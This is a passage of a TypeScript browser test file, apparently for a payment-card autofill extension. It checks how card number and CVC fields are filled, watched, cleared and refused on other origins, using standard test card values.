    const { result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(result).toEqual({ ok: true });
    const host = document.createElement("div");
    const root = host.attachShadow({ mode: "open" });
    document.body.append(host);
    // The check the addition asked for runs at the frame after the one asked here.
    for (let at = 0; at < 2; at += 1)
      // oxlint-disable-next-line no-await-in-loop -- one frame after another
      await new Promise(requestAnimationFrame);
    const frames = vi.spyOn(window, "requestAnimationFrame");
    const listening = vi.spyOn(document, "removeEventListener");
    try {
      // A change inside the new shadow tree is heard.
      root.append(document.createElement("p"));
      await vi.waitFor(() => expect(frames).toHaveBeenCalled());
      await new Promise(requestAnimationFrame);
      const removed = () => listening.mock.calls.map(([type]) => type);
      expect(removed()).not.toContain("beforeinput");
      // The person edits each filled input: nothing is left to take back.
      const { userEvent } = await import("vitest/browser");
      // The code input is full: a character typed is refused, and only a deletion edits it.
      for (const id of ["number", "cvc"]) {
        typed(window, id).focus();
        // oxlint-disable-next-line no-await-in-loop -- one input at a time
        await userEvent.type(typed(window, id), "{Backspace}");
      }
      // The watch ends: its listeners for the person's edits are gone.
      await vi.waitFor(() =>
        expect(removed()).toEqual(expect.arrayContaining(["beforeinput", "input", "change"])),
      );
    } finally {
      frames.mockRestore();
      listening.mockRestore();
    }
  });

  it("takes the values back on the worker's word", async () => {
    document.body.innerHTML = `<form><input id="number" type="tel">
      <input id="cvc" type="text" maxlength="3"></form>`;
    const filled = install(window, TOP);
    const { fillId } = await filled.fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(value(window, "number")).toBe("4111111111111111");
    await filled.clear(fillId);
    expect(value(window, "number")).toBe("");
    expect(value(window, "cvc")).toBe("");
  });

  it("tells the shortcut whether it still watches a fill's values", async () => {
    document.body.innerHTML = `<form><input id="number" type="tel"></form>`;
    const filled = install(window, TOP);
    const inputs = [{ field: "card-number" as const, target: byId("number") }];
    const { fillId } = await filled.fill(inputs);
    expect(await filled.watching(fillId)).toEqual({ ok: true, watching: true });
    expect(await filled.watching(crypto.randomUUID())).toEqual({ ok: true, watching: false });
    // A submitted form ends the watch: its values are the person's to send.
    document.forms[0]!.addEventListener("submit", (event) => event.preventDefault());
    document.forms[0]!.requestSubmit();
    expect(await filled.watching(fillId)).toEqual({ ok: true, watching: false });
    const again = await filled.fill(inputs); // So does the worker's word.
    await filled.clear(again.fillId);
    expect(await filled.watching(again.fillId)).toEqual({ ok: true, watching: false });
  });

  it("takes back a fill the worker gave up while it ran, and watches nothing", async () => {
    document.body.innerHTML = `<form><input id="number" type="tel">
      <input id="cvc" type="text" maxlength="3"></form>`;
    const filling = install(window, TOP);
    // The worker gives the fill up once it is typed and waits for the page's first
    // reaction, which listens for the window's `popstate`; the watch would hear `pagehide`.
    let withdrawn: Promise<unknown> | undefined;
    const listen = window.addEventListener.bind(window);
    const listening = vi
      .spyOn(window, "addEventListener")
      .mockImplementation((...args: Parameters<Window["addEventListener"]>) => {
        if (args[0] === "popstate" && value(window, "cvc") === "123" && !withdrawn) {
          const fillId = sent.find((message) => message["type"] === "card.fill.authorize")!;
          queueMicrotask(() => (withdrawn = filling.clear(fillId["fillId"] as string)));
        }
        listen(...args);
      });
    const unlistening = vi.spyOn(document, "removeEventListener");
    try {
      const { result } = await filling.fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
      expect(await withdrawn).toEqual({ ok: true });
      expect(result).toEqual({ ok: false, reason: "page-changed" });
      expect(value(window, "number")).toBe("");
      expect(value(window, "cvc")).toBe("");
      // The listeners for the person's edits are gone, and no watch began.
      expect(unlistening.mock.calls.map(([type]) => type)).toEqual(
        expect.arrayContaining(["beforeinput", "input", "change"]),
      );
      expect(listening.mock.calls.map(([type]) => type)).not.toContain("pagehide");
    } finally {
      listening.mockRestore();
      unlistening.mockRestore();
    }
  });

  it("refuses a page other than the judged one", async () => {
    document.body.innerHTML = `<input id="number" type="tel"><input id="cvc" maxlength="3">`;
    const elsewhere = install(window, "https://other.example.test");
    fills.clear();
    const fillId = crypto.randomUUID();
    let answer: unknown;
    listeners.at(-1)!(
      {
        version: 1,
        type: "card.fill.document",
        fillId,
        origin: TOP,
        path: "/checkout",
        expiresAt: Date.now() + 15_000,
        inputs: [{ field: "card-number", target: byId("number") }],
      },
      { id: "synthetic-extension" },
      (given) => (answer = given),
    );
    await vi.waitFor(() => expect(answer).toEqual({ ok: false, reason: "page-changed" }));
    expect(elsewhere).toBeDefined();
    expect(sent).toEqual([]);
  });

  it("answers the last four digits and brand the page shows beside the number", async () => {
    document.body.innerHTML = `<form><p>Pay with your Visa ending in 1881</p>
      <input id="number" type="tel"></form>`;
    expect(await install(window, TOP).hints(byId("number"))).toEqual({
      ok: true,
      last4: ["1881"],
      brands: ["Visa"],
    });
  });
});
